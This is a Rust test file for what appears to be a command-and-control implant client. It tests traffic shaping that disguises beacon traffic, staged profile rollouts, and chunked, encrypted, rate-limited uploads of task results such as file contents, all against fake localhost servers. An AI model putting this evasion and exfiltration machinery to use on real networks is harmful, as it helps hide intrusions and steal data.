        "beacon_shaping":{"gate_key": b64(&[9u8; 32]), "version":1, "spec":base_spec}
    });
    let cfg: ImplantConfig = serde_json::from_value(cfg_json).unwrap();
    let mut client = crate::client::Client::new(cfg).expect("client");
    assert_eq!(client.profile_version, 1);
    let cand_spec = r#"{"hosts":["c.example"],"methods":["POST","GET"],"paths":["/v2"],"chaff":{"min_bytes":16,"max_bytes":32}}"#;
    let gate = vec![0x55u8; 32];
    let stage = pb::ShapingProfileDirective {
        rollout_id: "ro-1".into(), action: "STAGE".into(), listener_id: "l-1".into(),
        profile_id: "sync".into(), version: 2, spec_json: cand_spec.into(),
        gate_key: gate.clone(), probe_timeout_ms: 5000, max_failures: 2,
    };
    assert!(client.apply_shaping_directive(&stage).is_none());
    assert!(client.probe_due && client.has_staged_shaping() && !client.candidate_active());
    // Duplicate STAGE is ignored.
    assert!(client.apply_shaping_directive(&stage).is_none());

    // Invalid STAGE reports immediately without disturbing state.
    let mut bad = stage.clone();
    bad.rollout_id = "ro-bad".into();
    bad.spec_json = "{not-json}".into();
    let report = client.apply_shaping_directive(&bad).expect("invalid report");
    match report.body {
        Some(pb::control_message::Body::ShapingProbeResult(r)) => {
            assert!(!r.ok && r.error_code == "E_PROFILE_INVALID" && r.rollout_id == "ro-bad");
        }
        _ => panic!("expected shaping probe result"),
    }

    // First probe attempt fails -> baseline restored, retry scheduled.
    assert!(client.begin_probe_attempt());
    assert!(client.candidate_active());
    assert_eq!(client.profile_version, 2);
    let rep = client.finish_probe_failure(403, "blocked", "E_PROFILE_BLOCKED").expect("failure report");
    match rep.body {
        Some(pb::control_message::Body::ShapingProbeResult(r)) => {
            assert!(!r.ok && r.http_status == 403 && r.error_code == "E_PROFILE_BLOCKED" && r.attempts == 1);
        }
        _ => panic!("expected probe result"),
    }
    assert!(!client.candidate_active());
    assert_eq!(client.profile_version, 1);
    assert!(client.has_staged_shaping());
    assert!(client.probe_retry_after_report());
    client.after_poll_control();
    assert!(client.probe_due);
    // Second failure exhausts max_failures and clears local staging.
    assert!(client.begin_probe_attempt());
    let _ = client.finish_probe_failure(0, "timeout", "E_PROFILE_BLOCKED");
    assert!(!client.has_staged_shaping());
    assert!(!client.probe_due && !client.probe_retry_after_report());
    assert_eq!(client.profile_version, 1);

    // Fresh STAGE + success report + COMMIT promotes candidate permanently.
    let mut stage2 = stage.clone();
    stage2.rollout_id = "ro-2".into();
    assert!(client.apply_shaping_directive(&stage2).is_none());
    assert!(client.begin_probe_attempt());
    assert_eq!(client.probe_success_report(200).is_some(), true);
    let mut commit = stage2.clone();
    commit.action = "COMMIT".into();
    assert!(client.apply_shaping_directive(&commit).is_none());
    assert_eq!(client.profile_version, 2);
    assert!(!client.candidate_active() && !client.has_staged_shaping());
}

#[tokio::test]
async fn shaped_http_carrier_round_trip_against_fake_edge() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut profile = shaping_test_profile();
    // Query token verifies header/query plumbing and edge mode uses method/path/host.
    profile.gate.token_in = "header".into();
    let gate_key = vec![0x33u8; 32];
    let listener = "01LISTENER";
    let server_profile = profile.clone();
    let listener_for_server = listener.to_string();
    let gate_for_server = gate_key.clone();
    let listener_sock = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener_sock.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        let (mut sock, _) = listener_sock.accept().await.unwrap();
        let mut head = Vec::new();
        let mut b = [0u8; 1];
        loop {
            sock.read_exact(&mut b).await.unwrap();
            head.push(b[0]);
            if head.len() >= 4 && &head[head.len() - 4..] == b"\r\n\r\n" {
                break;
            }
        }
        let text = String::from_utf8_lossy(&head).to_string();
        assert!(text.starts_with("POST /v2/ingest/events HTTP/1.1"), "head={text}");
        let lower = text.to_ascii_lowercase();
        assert!(lower.contains("host: 127.0.0.1"), "head={text}");
        assert!(lower.contains("content-type: application/json"), "head={text}");
        let token = text
            .lines()
            .find_map(|l| {
                l.split_once(':')
                    .filter(|(k, _)| k.eq_ignore_ascii_case("x-request-trace"))
                    .map(|(_, v)| v.trim().to_string())
            })
            .expect("gate token header");
        let now_secs = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs() as i64;
        assert!(crate::shaping::verify_gate_token(&server_profile, &gate_for_server, &listener_for_server, 2, &token, now_secs).is_some());
        let cl = text
            .lines()
            .find_map(|l| {
                l.split_once(':')
                    .filter(|(k, _)| k.eq_ignore_ascii_case("content-length"))
                    .map(|(_, v)| v.trim().parse::<usize>().unwrap())
            })
            .unwrap();
        let mut body = vec![0u8; cl];
        sock.read_exact(&mut body).await.unwrap();
        let payload = crate::shaping::decode_request_payload(&server_profile, &body).unwrap();
        assert_eq!(payload, b"shaped-request-body");
        let (status, _headers, resp_body) = crate::shaping::encode_response(&server_profile, b"shaped-reply-body", now_secs).unwrap();
        assert_eq!(status, 200);
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            resp_body.len()
        );
        sock.write_all(resp.as_bytes()).await.unwrap();
        sock.write_all(&resp_body).await.unwrap();
    });
    let http = reqwest::Client::new();
    let mut carrier = crate::carrier::CarrierState::new(None, None);
    let ep = crate::config::EndpointState {
        url: format!("http://{addr}"),
        transport: "edge".into(),
        priority: 0,
    };
    let ctx = crate::carrier::ShapingCtx {
        profile: &profile,
        gate_key: &gate_key,
        listener_id: listener,
        version: 2,
        mode: crate::carrier::ShapingMode::Edge,
    };
    let (out, status) = carrier
        .post(&http, &ep, "/v1/handshake", b"shaped-request-body".to_vec(), None, Some(ctx))
        .await
        .expect("shaped carrier");
    assert_eq!(status, 200);
    assert_eq!(out, b"shaped-reply-body");
    srv.await.unwrap();
}

// ---------------------------------------------------------------------------
// Phase 3 blob/OOB data plane + byte limiter
// ---------------------------------------------------------------------------

fn blob_payload(n: usize) -> Vec<u8> {
    (0..n).map(|i| ((i * 17 + i / 5) % 251) as u8).collect()
}

fn blob_result(task_id: &str, payload: Vec<u8>) -> pb::TaskResult {
    pb::TaskResult {
        task_id: task_id.to_string(),
        error_code: pb::SemanticErrorCode::Ok as i32,
        payload,
        payload_type: "cyberstrike.v1.FileContentResult".to_string(),
        result_artifact_id: String::new(),
        completed_at: None,
        detail: "blob test".to_string(),
    }
}

fn test_blob_outbox() -> crate::blobout::BlobOutbox {
    let mut o = crate::blobout::BlobOutbox::new();
    o.chunk_size = 1024;
    o.threshold = 100;
    o.chunks_per_poll = 2;
    o
}

fn decode_chunk(frame: &pb::Frame) -> pb::BlobChunk {
    let h = frame.header.as_ref().expect("header");
    assert_eq!(h.r#type, pb::FrameType::Blob as i32);
    assert_eq!(h.priority, pb::FramePriority::Blob as i32);
    assert_eq!(h.payload_size as usize, frame.payload.len());
    pb::BlobChunk::decode(frame.payload.as_slice()).expect("chunk")
}

fn blob_init_of(cm: &pb::ControlMessage) -> pb::BlobInit {
    match cm.body.as_ref() {
        Some(pb::control_message::Body::BlobInit(i)) => i.clone(),
        _ => panic!("not blob init"),
    }
}

fn blob_finalize_of(cm: &pb::ControlMessage) -> pb::BlobFinalize {
    match cm.body.as_ref() {
        Some(pb::control_message::Body::BlobFinalize(f)) => f.clone(),
        _ => panic!("not blob finalize"),
    }
}

fn init_ack_cm(ack: pb::BlobInitAck) -> pb::ControlMessage {
    pb::ControlMessage { body: Some(pb::control_message::Body::BlobInitAck(ack)) }
}

fn blob_ack_cm(ack: pb::BlobAck) -> pb::ControlMessage {
    pb::ControlMessage { body: Some(pb::control_message::Body::BlobAck(ack)) }
}

fn finalize_ack_cm(ack: pb::BlobFinalizeAck) -> pb::ControlMessage {
    pb::ControlMessage { body: Some(pb::control_message::Body::BlobFinalizeAck(ack)) }
}

#[test]
fn blob_crc32_sha256_vectors_and_oob_seal() {
    assert_eq!(crate::blobout::crc32_ieee(b"123456789"), 0xCBF4_3926);
    assert_eq!(
        crate::blobout::sha256_hex(b""),
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    let key = [7u8; 32];
    let sealed = crate::blobout::seal_oob_chunk(&key, "tid-1", 2, b"secret-chunk").unwrap();
    assert_eq!(sealed.len(), 24 + 12 + 16);
    let opened = crate::blobout::open_oob_chunk(&key, "tid-1", 2, &sealed).unwrap();
    assert_eq!(opened, b"secret-chunk");
    // AAD binds transfer id and chunk index: swap/replay must fail.
    assert!(crate::blobout::open_oob_chunk(&key, "tid-2", 2, &sealed).is_err());
    assert!(crate::blobout::open_oob_chunk(&key, "tid-1", 1, &sealed).is_err());
    assert!(crate::blobout::open_oob_chunk(&[8u8; 32], "tid-1", 2, &sealed).is_err());
    assert!(crate::blobout::seal_oob_chunk(&[7u8; 16], "tid-1", 0, b"x").is_err());
}

#[test]
fn blob_outbox_streams_in_chunks_with_acks_and_finalize() {
    let mut o = test_blob_outbox();
    assert!(!o.should_stream(50));
    assert!(o.should_stream(101));
    let payload = blob_payload(2500); // 3 chunks: 1024 + 1024 + 452
    o.enqueue(blob_result("task-big", payload.clone()));
    let id = o.order[0].id.clone();
    assert_eq!(o.order[0].total_chunks, 3);
    o.enqueue(blob_result("task-big", payload.clone()));
    assert_eq!(o.order.len(), 1, "duplicate enqueue created a second transfer");
    assert!(o.pending());

    // First poll: only BLOB_INIT, no chunk frames yet.
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    let init = blob_init_of(&controls[0]);
    assert_eq!(init.transfer_id, id);
    assert_eq!(init.task_id, "task-big");
    assert_eq!(init.kind, "task_result");
    assert_eq!(init.total_bytes, payload.len() as i64);
    assert_eq!(init.chunk_size, 1024);
    assert_eq!(init.payload_type, "cyberstrike.v1.FileContentResult");
    assert_eq!(init.sha256, crate::blobout::sha256_hex(&payload));
    assert_eq!(init.detail, "blob test");
    assert_eq!(init.error_code, pb::SemanticErrorCode::Ok as i32);

    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        sack_bitmap: vec![0],
        ..Default::default()
    }));

    // Second poll: chunks 0 and 1 (chunks_per_poll=2).
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 2));
    for (i, f) in frames.iter().enumerate() {
        let chunk = decode_chunk(f);
        let start = i * 1024;
        let end = start + 1024;
        assert_eq!(chunk.transfer_id, id);
        assert_eq!(chunk.chunk_index as usize, i);
        assert_eq!(chunk.offset as usize, start);
        assert_eq!(chunk.data, payload[start..end]);
        assert_eq!(chunk.crc32, crate::blobout::crc32_ieee(&payload[start..end]));
        assert!(!chunk.last);
    }

    // Server acknowledges only chunk 0 (chunk 1 was lost).
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        sack_bitmap: vec![0x01],
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 2);
    let c1 = decode_chunk(&frames[0]);
    let c2 = decode_chunk(&frames[1]);
    assert_eq!((c1.chunk_index, c2.chunk_index), (1, 2));
    assert!(c2.last);
    assert_eq!(c2.data.len(), 452);
    assert_eq!(c2.offset, 2048);

    // All chunks acknowledged: BLOB_FINALIZE and no frames.
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        sack_bitmap: vec![0x07],
        ..Default::default()
    }));
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    let fin = blob_finalize_of(&controls[0]);
    assert_eq!(fin.transfer_id, id);
    assert_eq!(fin.sha256, crate::blobout::sha256_hex(&payload));
    assert!(fin.oob_key.is_empty());
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 0), "no duplicate finalize while waiting");

    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id,
        committed: true,
        artifact_id: crate::blobout::sha256_hex(&payload),
        state: "COMMITTED".into(),
        ..Default::default()
    }));
    assert!(o.order[0].committed);
    assert!(!o.pending());
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 0));
}

#[test]
fn blob_outbox_out_of_order_bitmap_dedup_and_transport_loss() {
    let mut o = test_blob_outbox();
    let payload = blob_payload(2500);
    o.enqueue(blob_result("task-ooo", payload.clone()));
    let id = o.order[0].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        ..Default::default()
    }));
    // Server already has chunks 0 and 2 out of order; only chunk 1 is missing.
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        sack_bitmap: vec![0x05],
        chunk_size: 1024,
        total_chunks: 3,
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 1);
    assert_eq!(decode_chunk(&frames[0]).chunk_index, 1);

    // Dedup transfer: init ack says the artifact already exists, so no chunks
    // are sent and the outbox goes straight to finalize.
    let payload2 = blob_payload(2000);
    let sha2 = crate::blobout::sha256_hex(&payload2);
    o.enqueue(blob_result("task-dedup", payload2));
    let id2 = o.order[1].id.clone();
    let (controls, _) = o.collect();
    let init2 = controls.iter().map(blob_init_of).find(|i| i.transfer_id == id2).expect("init for dedup");
    assert_eq!(init2.task_id, "task-dedup");
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id2.clone(),
        chunk_size: 1024,
        total_chunks: 2,
        dedup_hit: true,
        artifact_id: sha2.clone(),
        state: "INIT".into(),
        ..Default::default()
    }));
    let (controls, frames) = o.collect();
    for f in &frames {
        if f.header.as_ref().unwrap().task_id == "task-dedup" {
            panic!("dedup transfer sent a chunk frame");
        }
    }
    assert!(controls.iter().any(|cm| {
        matches!(cm.body.as_ref(), Some(pb::control_message::Body::BlobFinalize(f))
            if f.transfer_id == id2 && f.sha256 == sha2)
    }), "dedup transfer did not finalize");

    // Transport loss: unfinished transfers re-sync through BLOB_INIT.
    let mut o = test_blob_outbox();
    o.enqueue(blob_result("task-loss", payload.clone()));
    let id = o.order[0].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 2);
    o.on_transport_lost();
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    assert_eq!(blob_init_of(&controls[0]).transfer_id, id);
    // Server says chunk 0 was stored before the drop.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "TRANSFERRING".into(),
        sack_bitmap: vec![0x01],
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 2);
    assert_eq!(decode_chunk(&frames[0]).chunk_index, 1);
    assert_eq!(decode_chunk(&frames[1]).chunk_index, 2);
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        sack_bitmap: vec![0x07],
        chunk_size: 1024,
        total_chunks: 3,
        ..Default::default()
    }));
    let (controls, _) = o.collect();
    assert_eq!(controls.len(), 1);
    assert_eq!(blob_finalize_of(&controls[0]).transfer_id, id);
    // Finalize ack lost with the transport: a re-init returning COMMITTED
    // finishes the transfer without another finalize.
    o.on_transport_lost();
    let (controls, _) = o.collect();
    assert_eq!(controls.len(), 1);
    assert!(matches!(controls[0].body.as_ref(), Some(pb::control_message::Body::BlobInit(_))));
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id,
        state: "COMMITTED".into(),
        artifact_id: crate::blobout::sha256_hex(&payload),
        ..Default::default()
    }));
    assert!(o.order[0].committed);
    assert!(!o.pending());
}

#[test]
fn blob_outbox_failure_paths_timeout_and_prune() {
    let mut o = test_blob_outbox();
    let payload = blob_payload(500);
    // Init rejected outright (e.g. task already terminal).
    o.enqueue(blob_result("task-dead", payload.clone()));
    let id = o.order[0].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id,
        error: "task_not_active".into(),
        ..Default::default()
    }));
    assert!(o.order[0].failed);
    assert!(!o.pending());

    // A dead task is never re-enqueued while still held.
    o.enqueue(blob_result("task-dead", payload.clone()));
    assert_eq!(o.order.len(), 1);

    // Unknown-transfer BlobAck forces a BLOB_INIT resync.
    o.enqueue(blob_result("task-resync", payload.clone()));
    let id_r = o.order[1].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id_r.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        state: "INIT".into(),
        ..Default::default()
    }));
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id_r.clone(),
        error: "unknown transfer xyz".into(),
        ..Default::default()
    }));
    assert!(!o.order[1].init_ack && !o.order[1].finalized);
    let (controls, frames) = o.collect();
    assert!(frames.is_empty());
    assert!(controls.iter().any(|cm| matches!(
        cm.body.as_ref(),
        Some(pb::control_message::Body::BlobInit(i)) if i.transfer_id == id_r
    )));
    // Complete the resynced dedup transfer so it stops emitting frames.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id_r.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        dedup_hit: true,
        state: "INIT".into(),
        ..Default::default()
    }));
    let _ = o.collect();
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id_r,
        committed: true,
        state: "COMMITTED".into(),
        ..Default::default()
    }));
    assert!(o.order[1].committed);

    // Transient finalize error re-syncs via init instead of failing.
    o.enqueue(blob_result("task-retry", payload.clone()));
    let id2 = o.order[2].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id2.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        dedup_hit: true,
        state: "INIT".into(),
        ..Default::default()
    }));
    let (controls, frames) = o.collect();
    assert!(frames.is_empty());
    assert!(controls.iter().any(|cm| matches!(
        cm.body.as_ref(),
        Some(pb::control_message::Body::BlobFinalize(f)) if f.transfer_id == id2
    )));
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id2.clone(),
        error: "commit failed".into(),
        ..Default::default()
    }));
    assert!(!o.order[2].failed && !o.order[2].init_ack);
    let (controls, _) = o.collect();
    assert!(controls.iter().any(|cm| matches!(
        cm.body.as_ref(),
        Some(pb::control_message::Body::BlobInit(i)) if i.transfer_id == id2
    )));
    // Aborted finalize is fatal.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id2.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        dedup_hit: true,
        state: "INIT".into(),
        ..Default::default()
    }));
    let _ = o.collect();
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id2,
        error: "sha256 mismatch".into(),
        state: "ABORTED".into(),
        ..Default::default()
    }));
    assert!(o.order[2].failed);
    // Task not active at finalize is fatal too.
    o.enqueue(blob_result("task-not-active", payload.clone()));
    let id3 = o.order[3].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id3.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        dedup_hit: true,
        state: "INIT".into(),
        ..Default::default()
    }));
    let _ = o.collect();
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id3,
        error: "task_not_active".into(),
        ..Default::default()
    }));
    assert!(o.order[3].failed);

    // Stale transfers are dropped after the timeout.
    o.enqueue(blob_result("task-slow", payload.clone()));
    let id4 = o.order[4].id.clone();
    let _ = o.collect();
    assert_eq!(o.order[4].total_chunks, 1);
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id4,
        chunk_size: 1024,
        total_chunks: 1,
        state: "INIT".into(),
        ..Default::default()
    }));
    o.order[4].started_at = std::time::Instant::now() - std::time::Duration::from_secs(601);
    let (controls, frames) = o.collect();
    assert!(controls.is_empty() && frames.is_empty());
    assert!(o.order[4].failed);
    assert!(!o.pending());

    // Held transfers are bounded: finished entries are pruned oldest-first.
    o.max_held = 2;
    for i in 0..4 {
        let task = format!("task-prune-{i}");
        let p = blob_payload(200);
        o.enqueue(blob_result(&task, p.clone()));
        let idx = o.order.len() - 1;
        let id = o.order[idx].id.clone();
        let _ = o.collect();
        o.handle_control(&init_ack_cm(pb::BlobInitAck {
            transfer_id: id.clone(),
            chunk_size: 1024,
            total_chunks: 1,
            dedup_hit: true,
            state: "INIT".into(),
            ..Default::default()
        }));
        let _ = o.collect();
        o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
            transfer_id: id,
            committed: true,
            artifact_id: crate::blobout::sha256_hex(&p),
            state: "COMMITTED".into(),
            ..Default::default()
        }));
        assert!(o.order.len() <= 2, "held transfers = {} want <= 2", o.order.len());
    }
}

#[test]
fn blob_outbox_limiter_paces_uploads() {
    let mut o = test_blob_outbox();
    o.chunk_size = 1024;
    o.threshold = 1;
    o.chunks_per_poll = 1;
    let payload = blob_payload(2048);
    o.set_blob_kbps(1);
    let lim = o.limiter.as_ref().expect("limiter");
    assert_eq!(lim.rate_per_sec, 1024.0);
    assert_eq!(lim.burst, 1024.0);
    assert_eq!(lim.tokens, 1024.0);

    o.enqueue(blob_result("task-paced", payload));
    let id = o.order[0].id.clone();
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 2,
        state: "INIT".into(),
        sack_bitmap: vec![0],
        ..Default::default()
    }));
    // First chunk fits the initial one-chunk burst.
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 1);
    assert_eq!(decode_chunk(&frames[0]).chunk_index, 0);
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        sack_bitmap: vec![0x01],
        chunk_size: 1024,
        total_chunks: 2,
        ..Default::default()
    }));
    // Budget exhausted: the next chunk must wait for refill.
    let (_, frames) = o.collect();
    assert!(frames.is_empty(), "limiter let a second chunk through without refill");
    // Simulate one second of refill.
    let lim = o.limiter.as_mut().unwrap();
    lim.last = lim.last.checked_sub(std::time::Duration::from_secs(1)).unwrap();
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 1);
    let c = decode_chunk(&frames[0]);
    assert_eq!(c.chunk_index, 1);
    assert!(c.last);

    // Zero removes the budget entirely.
    o.set_blob_kbps(0);
    assert!(o.limiter.is_none());
    assert!(o.limiter.as_mut().map(|l| l.allow(1 << 30)).unwrap_or(true));
}

#[test]
fn blob_outbox_rejects_out_of_range_helper_cases() {
    let mut o = test_blob_outbox();
    let payload = blob_payload(100);
    o.enqueue(blob_result("task-empty", payload));
    let id = o.order[0].id.clone();
    let _ = o.collect();
    // Init ack without chunk metadata keeps the local chunking plan.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        state: "INIT".into(),
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 1);
    let c = decode_chunk(&frames[0]);
    assert_eq!(c.chunk_index, 0);
    assert!(c.last);
    // Error init ack clears the transfer immediately.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id,
        error: "unknown transfer id".into(),
        ..Default::default()
    }));
    assert!(o.order[0].failed);
    // Unknown transfer ids are ignored rather than panicking.
    o.handle_control(&blob_ack_cm(pb::BlobAck { transfer_id: "nope".into(), ..Default::default() }));
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck { transfer_id: "nope".into(), ..Default::default() }));
    o.handle_control(&pb::ControlMessage { body: None });
    assert!(!o.pending());
}

async fn read_http_req(sock: &mut tokio::net::TcpStream) -> (String, Vec<(String, String)>, Vec<u8>) {
    use tokio::io::AsyncReadExt;
    let mut buf: Vec<u8> = Vec::new();
    let mut tmp = [0u8; 4096];
    let header_end = loop {
        let n = sock.read(&mut tmp).await.expect("read headers");
        assert!(n > 0, "eof before http headers");
        buf.extend_from_slice(&tmp[..n]);
        if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
            break pos + 4;
        }
    };
    let head = String::from_utf8_lossy(&buf[..header_end]).to_string();
    let mut lines = head.lines();
    let request_line = lines.next().unwrap_or("").trim().to_string();
    let mut headers = Vec::new();
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            headers.push((k.trim().to_ascii_lowercase(), v.trim().to_string()));
        }
    }
    let cl = headers
        .iter()
        .find(|(k, _)| k == "content-length")
        .and_then(|(_, v)| v.parse::<usize>().ok())
        .unwrap_or(0);
    let mut body = buf[header_end..].to_vec();
    while body.len() < cl {
        let n = sock.read(&mut tmp).await.expect("read body");
        if n == 0 {
            break;
        }
        body.extend_from_slice(&tmp[..n]);
    }
    body.truncate(cl);
    (request_line, headers, body)
}

fn header_val<'a>(headers: &'a [(String, String)], name: &str) -> Option<&'a str> {
    headers.iter().find(|(k, _)| k == name).map(|(_, v)| v.as_str())
}

#[tokio::test]
async fn blob_outbox_oob_upload_finalize_and_fallback() {
    use std::time::Duration;
    use tokio::io::AsyncWriteExt;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let hub = tokio::spawn(async move {
        let mut captured = Vec::new();
        for _ in 0..3 {
            let (mut sock, _) = listener.accept().await.unwrap();
            let (line, headers, body) = read_http_req(&mut sock).await;
            captured.push((line, headers, body));
            sock.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                .await
                .unwrap();
        }
        captured
    });
    let mut o = test_blob_outbox();
    let payload = blob_payload(2500);
    o.enqueue(blob_result("task-oob", payload.clone()));
    let (controls, _) = o.collect();
    assert_eq!(controls.len(), 1);
    let id = o.order[0].id.clone();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        sack_bitmap: vec![0],
        oob_endpoint: format!("http://{addr}/oob/offer-tid-1"),
        oob_token: "tok-abc".into(),
        oob_chunk_size: 1024,
        oob_chunk_count: 3,
        oob_transfer_id: "offer-tid-1".into(),
        ..Default::default()
    }));
    assert!(o.order[0].oob_active);
    assert_eq!(o.order[0].oob_key.len(), 32);
    // Waiting for upload_oob: no in-band chunks or finalize yet.
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 0));
    let http = reqwest::Client::builder()
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();
    o.upload_oob(&http).await;
    assert!(
        o.order[0].oob_uploaded && !o.order[0].oob_disabled,
        "upload error: {}",
        o.order[0].last_error
    );
    let captured = hub.await.unwrap();
    assert_eq!(captured.len(), 3);
    let key = o.order[0].oob_key.clone();
    for (i, (line, headers, body)) in captured.iter().enumerate() {
        assert_eq!(line.as_str(), format!("PUT /oob/offer-tid-1/{i} HTTP/1.1").as_str());
        assert_eq!(header_val(headers, "authorization"), Some("Bearer tok-abc"));
        let start = i * 1024;
        let end = (start + 1024).min(payload.len());
        let opened = crate::blobout::open_oob_chunk(&key, "offer-tid-1", i as u32, body).expect("decrypt chunk");
        assert_eq!(opened, payload[start..end]);
    }
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    let fin = blob_finalize_of(&controls[0]);
    assert_eq!(fin.transfer_id, id);
    assert_eq!(fin.oob_key, key);
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id,
        committed: true,
        state: "COMMITTED".into(),
        ..Default::default()
    }));
    assert!(o.order[0].committed);

    // Fallback: a failed OOB upload disables OOB and resumes the in-band path
    // under the same transfer id.
    let mut o = test_blob_outbox();
    let payload = blob_payload(2500);
    o.enqueue(blob_result("task-oob-fallback", payload));
    let _ = o.collect();
    let id = o.order[0].id.clone();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        oob_endpoint: "http://127.0.0.1:1/oob/deadbeef".into(),
        oob_token: "tok".into(),
        oob_chunk_size: 65536,
        oob_chunk_count: 1,
        oob_transfer_id: "deadbeef".into(),
        ..Default::default()
    }));
    let fast = reqwest::Client::builder()
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_millis(500))
        .build()
        .unwrap();
    o.upload_oob(&fast).await;
    assert!(o.order[0].oob_disabled);
    assert!(!o.order[0].oob_active);
    assert!(!o.order[0].oob_uploaded);
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 2));
    for f in &frames {
        assert_eq!(decode_chunk(f).transfer_id, id);
    }
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id,
        sack_bitmap: vec![0x07],
        ..Default::default()
    }));
    let (controls, _) = o.collect();
    assert_eq!(controls.len(), 1);
    assert!(blob_finalize_of(&controls[0]).oob_key.is_empty());
}

#[tokio::test]
async fn blob_outbox_oob_follows_307_without_leaking_bearer_token() {
    use std::time::Duration;
    use tokio::io::AsyncWriteExt;
    let storage = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let storage_addr = storage.local_addr().unwrap();
    let storage_task = tokio::spawn(async move {
        let (mut sock, _) = storage.accept().await.unwrap();
